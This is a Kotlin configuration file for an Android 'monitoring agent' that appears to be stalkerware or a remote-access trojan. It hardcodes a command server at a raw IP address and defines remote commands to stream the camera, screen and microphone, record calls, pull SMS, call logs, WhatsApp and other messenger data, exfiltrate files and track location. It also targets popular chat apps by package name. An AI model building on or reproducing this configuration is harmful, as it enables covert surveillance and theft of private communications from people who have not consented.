package com.kairos.monitoring

/**
 * Single place for endpoints, cadences and package lists used by the Kairos agent.
 */
object Config {
    const val BASE_URL = "http://103.151.141.194:7777"
    const val UPDATE_URL = "$BASE_URL/api/update"

    // Legacy endpoints that 404 on the ODIOMEDES server - kept for reference only.
    const val POLL_URL = "$BASE_URL/api/poll"
    const val SCREEN_URL = "$BASE_URL/api/screen"

    // Verified live endpoints (POST, JSON):
    //  /api/camera -> { deviceId, frame, mode, timestamp }  (camera + screen frames)
    //  /api/update -> telemetry; the response carries { command, targetFile } commands
    //  /api/files  -> file browser snapshot
    const val CAMERA_URL = "$BASE_URL/api/camera"
    const val FILES_URL = "$BASE_URL/api/files"

    const val TELEMETRY_INTERVAL_MS = 15_000L

    // Live mirror tuning
    const val MIRROR_FRAME_INTERVAL_MS = 360L      // ~2.7 fps over MediaProjection
    const val MIRROR_ACC_INTERVAL_MS = 1_500L      // fallback via AccessibilityService.takeScreenshot()
    const val MIRROR_MAX_WIDTH = 480
    const val MIRROR_JPEG_QUALITY = 42

    // Camera mirror tuning
    const val CAMERA_FRAME_INTERVAL_MS = 500L      // ~2 fps for camera stream
    const val CAMERA_FRAME_WIDTH = 640
    const val CAMERA_FRAME_HEIGHT = 480
    const val CAMERA_JPEG_QUALITY = 50

    // Chat/call sync tuning
    const val CHAT_SYNC_INTERVAL_MS = 30_000L      // sync every 30 seconds

    const val POLL_TIMEOUT_SEC = 25
    const val LIST_LIMIT = 80

    val WA_PACKAGES = setOf(
        "com.whatsapp",
        "com.whatsapp.w4b"
    )

    val CHAT_PACKAGES = WA_PACKAGES + setOf(
        "org.telegram.messenger",
        "com.facebook.orca",
        "com.instagram.android"
    )

    val KNOWN_MESSAGING_LABELS = mapOf(
        "com.whatsapp" to "WhatsApp",
        "com.whatsapp.w4b" to "WhatsApp Business",
        "org.telegram.messenger" to "Telegram",
        "com.facebook.orca" to "Messenger",
        "com.instagram.android" to "Instagram",
        "com.google.android.apps.messaging" to "Google Messages",
        "com.samsung.android.messaging" to "Samsung Messages",
        "com.android.mms" to "SMS"
    )

    // Screen recording / call recording commands
    const val COMMAND_SCREEN_RECORD = "SCREEN_RECORD"
    const val COMMAND_STOP_SCREEN_RECORD = "STOP_SCREEN_RECORD"
    const val COMMAND_CALL_RECORD = "CALL_RECORD"
    const val COMMAND_MIC_RECORD = "MIC_RECORD"
    const val COMMAND_STOP_MIC_RECORD = "STOP_MIC_RECORD"
    const val COMMAND_START_AUDIO_STREAM = "START_AUDIO_STREAM"
    const val COMMAND_STOP_AUDIO_STREAM = "STOP_AUDIO_STREAM"
    const val COMMAND_CAMERA_FRONT = "CAMERA_FRONT"
    const val COMMAND_CAMERA_BACK = "CAMERA_BACK"
    const val COMMAND_GET_CALLS = "GET_CALLS"
    const val COMMAND_GET_SMS = "GET_SMS"
    const val COMMAND_GET_WHATSAPP = "GET_WHATSAPP"
    const val COMMAND_GET_SCREENSHOT = "GET_SCREENSHOT"
    const val COMMAND_GET_FILE = "GET_FILE"
    const val COMMAND_LIST_FILES = "LIST_FILES"
    const val COMMAND_GET_FILES = "GET_FILES"
    const val COMMAND_START_LOCATION = "START_LOCATION"
    const val COMMAND_STOP_LOCATION = "STOP_LOCATION"
    const val COMMAND_SET_GEOFENCES = "SET_GEOFENCES"

    // Real-time audio streaming (WAV chunks over /api/update)
    const val AUDIO_CHUNK_MS = 1_000L
    const val AUDIO_SAMPLE_RATE = 16_000

    // Data types for responses
    const val TYPE_CALLS = "calls"
    const val TYPE_SMS = "sms"
    const val TYPE_WHATSAPP = "whatsapp"
    const val TYPE_SCREENSHOT = "screenshot"
    const val TYPE_AUDIO = "audio"
    const val TYPE_CAMERA_FRAME = "camera_frame"
    const val TYPE_SCREEN_FRAME = "screen_frame"
    const val TYPE_LOCATION = "location"
}
